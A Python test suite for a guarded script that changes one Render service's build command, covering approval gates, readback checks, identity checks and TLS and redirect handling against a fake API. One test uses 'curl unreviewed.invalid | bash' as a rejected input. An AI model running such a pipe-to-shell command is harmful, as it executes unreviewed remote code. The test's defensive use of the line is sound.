"""Value-free Render build-setting tests. Never connect to Render or modify deployment."""
from copy import deepcopy
from http.client import HTTPException
import json
import ssl
import unittest
from unittest.mock import Mock, patch

from scripts import tiq72_update_isolated_render_build as update


def service(build=update.OLD_BUILD):
    return {
        "id": update.SERVICE,
        "ownerId": update.WORKSPACE,
        "name": update.NAME,
        "repo": update.REPO,
        "branch": "main",
        "rootDir": "",
        "type": "web_service",
        "autoDeployTrigger": "off",
        "serviceDetails": {
            "envSpecificDetails": {
                "buildCommand": build,
                "startCommand": update.START,
            },
        },
    }


class FakeRender:
    def __init__(self, state=None, *, ignore_patch=False):
        self.state = service() if state is None else deepcopy(state)
        self.calls = []
        self.ignore_patch = ignore_patch

    def __call__(self, method, token, payload=None):
        assert token == "inert_test_token_value"
        self.calls.append((method, payload))
        if method == "PATCH":
            assert payload == {
                "serviceDetails": {"buildCommand": update.NEW_BUILD}
            }
            if not self.ignore_patch:
                self.state["serviceDetails"]["envSpecificDetails"][
                    "buildCommand"
                ] = update.NEW_BUILD
        return deepcopy(self.state)


class IsolatedBuildRepairTests(unittest.TestCase):
    def test_review_does_not_mutate_or_deploy(self):
        api = FakeRender()
        result = update.reconcile_build(
            apply=False, request=api, token="inert_test_token_value")
        self.assertEqual(result, "reviewed_isolated_test_build_change_ready_not_applied")
        self.assertEqual(api.calls, [("GET", None)])

    def test_manual_approval_changes_only_build_command_with_readback(self):
        api = FakeRender()
        result = update.reconcile_build(
            apply=True, approval=update.APPROVAL,
            request=api, token="inert_test_token_value")
        self.assertEqual(result, "isolated_test_build_setting_updated_deploy_still_required")
        self.assertEqual([x[0] for x in api.calls], ["GET", "PATCH", "GET"])
        self.assertEqual(api.state["serviceDetails"]["envSpecificDetails"]["startCommand"],
                         update.START)
        self.assertEqual(api.state["autoDeployTrigger"], "off")

    def test_previous_less_restrictive_build_is_replaced_without_touching_start(self):
        api = FakeRender(service(update.PREVIOUS_BUILD))
        result = update.reconcile_build(
            apply=True, approval=update.APPROVAL,
            request=api, token="inert_test_token_value")
        self.assertEqual(result, "isolated_test_build_setting_updated_deploy_still_required")
        self.assertEqual(api.state["serviceDetails"]["envSpecificDetails"]["buildCommand"],
                         "sh scripts/tiq72_install_isolated_dependencies.sh")
        self.assertEqual(api.state["serviceDetails"]["envSpecificDetails"]["startCommand"],
                         update.START)
        self.assertEqual([method for method, _ in api.calls],
                         ["GET", "PATCH", "GET"])

    def test_build_target_is_strict_installer_only(self):
        self.assertEqual(update.NEW_BUILD, "sh scripts/tiq72_install_isolated_dependencies.sh")
        self.assertEqual(update.PREVIOUS_BUILD, "bash scripts/tiq72-isolated-render-build.sh")
        self.assertNotEqual(update.NEW_BUILD, update.OLD_BUILD)
        self.assertNotEqual(update.NEW_BUILD, update.PREVIOUS_BUILD)

    def test_missing_approval_refuses_before_patch(self):
        api = FakeRender()
        with self.assertRaisesRegex(update.GuardDenied, "operator_review_required"):
            update.reconcile_build(
                apply=True, request=api, token="inert_test_token_value")
        self.assertEqual(api.calls, [("GET", None)])

    def test_refuses_wrong_workspaces_branches_and_hold_start(self):
        for section, name, replacement in [
            ("root", "ownerId", "tea-other"),
            ("root", "id", "srv-other"),
            ("root", "branch", "release/prod"),
            ("root", "autoDeployTrigger", "commit"),
            ("nested", "startCommand", "node payment-enabled.mjs"),
        ]:
            with self.subTest(section=section, name=name):
                state = service()
                if section == "root":
                    state[name] = replacement
                else:
                    state["serviceDetails"]["envSpecificDetails"][name] = replacement
                api = FakeRender(state)
                with self.assertRaises(update.GuardDenied):
                    update.reconcile_build(
                        apply=True, approval=update.APPROVAL,
                        request=api, token="inert_test_token_value")
                self.assertEqual(api.calls, [("GET", None)])

    def test_refuses_unknown_build_command(self):
        with self.assertRaisesRegex(update.GuardDenied, "unexpected_build_command"):
            update.assert_identity(service("curl unreviewed.invalid | bash"))

    def test_fails_if_render_does_not_apply_exact_change(self):
        api = FakeRender(ignore_patch=True)
        with self.assertRaisesRegex(update.GuardDenied, "render_build_readback_mismatch"):
            update.reconcile_build(
                apply=True, approval=update.APPROVAL,
                request=api, token="inert_test_token_value")
        self.assertEqual([x[0] for x in api.calls], ["GET", "PATCH", "GET"])

    def test_idempotent_if_build_already_installed(self):
        api = FakeRender(service(update.NEW_BUILD))
        result = update.reconcile_build(
            apply=True, approval="", request=api, token="inert_test_token_value")
        self.assertEqual(result, "existing_isolated_build_setting_already_updated")
        self.assertEqual(api.calls, [("GET", None)])


class IsolatedBuildTransportTests(unittest.TestCase):
    def setUp(self):
        factory = patch.object(update, "HTTPSConnection")
        self.open = factory.start()
        self.addCleanup(factory.stop)
        self.connection = self.open.return_value
        self.response = self.connection.getresponse.return_value
        self.response.status = 200
        self.response.read.return_value = b'{"serviceDetails":{}}'
        self.token = "".join(("synthetic", "-", "render", "-", "fixture"))

    def test_patch_uses_fixed_endpoint_and_verified_tls(self):
        payload = {"serviceDetails": {"buildCommand": update.NEW_BUILD}}
        self.assertEqual(update.http_json("PATCH", self.token, payload),
                         {"serviceDetails": {}})
        self.assertEqual(self.open.call_count, 1)
        self.assertEqual(self.open.call_args.args, ("api.render.com",))
        self.assertEqual(self.open.call_args.kwargs["port"], 443)
        context = self.open.call_args.kwargs["context"]
        self.assertTrue(context.check_hostname)
        self.assertEqual(context.verify_mode, ssl.CERT_REQUIRED)
        args, kwargs = self.connection.request.call_args
        self.assertEqual(args, ("PATCH", f"/v1/services/{update.SERVICE}"))
        self.assertEqual(json.loads(kwargs["body"]), payload)
        self.assertEqual(kwargs["headers"]["Authorization"], "Bearer " + self.token)
        self.response.read.assert_called_once_with(update.MAX_BODY_BYTES + 1)
        self.connection.close.assert_called_once_with()

    def test_redirects_are_denied_without_following_or_reading(self):
        for status in (301, 302, 307, 308):
            with self.subTest(status=status):
                self.open.reset_mock()
                self.response.status = status
                self.response.getheader = Mock()
                with self.assertRaisesRegex(update.GuardDenied, "render_api_unexpected_status"):
                    update.http_json("PATCH", self.token, {"serviceDetails": {}})
                self.assertEqual(self.open.call_count, 1)
                self.assertEqual(self.connection.request.call_count, 1)
                self.response.getheader.assert_not_called()
                self.response.read.assert_not_called()
                self.connection.close.assert_called_once_with()

    def test_oversized_body_denied_and_connection_closed(self):
        self.response.read.return_value = b" " * (update.MAX_BODY_BYTES + 1)
        with self.assertRaisesRegex(update.GuardDenied, "render_api_response_too_large"):
            update.http_json("GET", self.token)
        self.response.read.assert_called_once_with(update.MAX_BODY_BYTES + 1)
        self.connection.close.assert_called_once_with()

    def test_transport_failure_retains_only_stable_category(self):
        self.connection.getresponse.side_effect = HTTPException(self.token)
        with self.assertRaisesRegex(update.GuardDenied, "^render_api_unavailable_or_denied$"):
            update.http_json("GET", self.token)
        self.connection.close.assert_called_once_with()


if __name__ == "__main__":
    unittest.main()
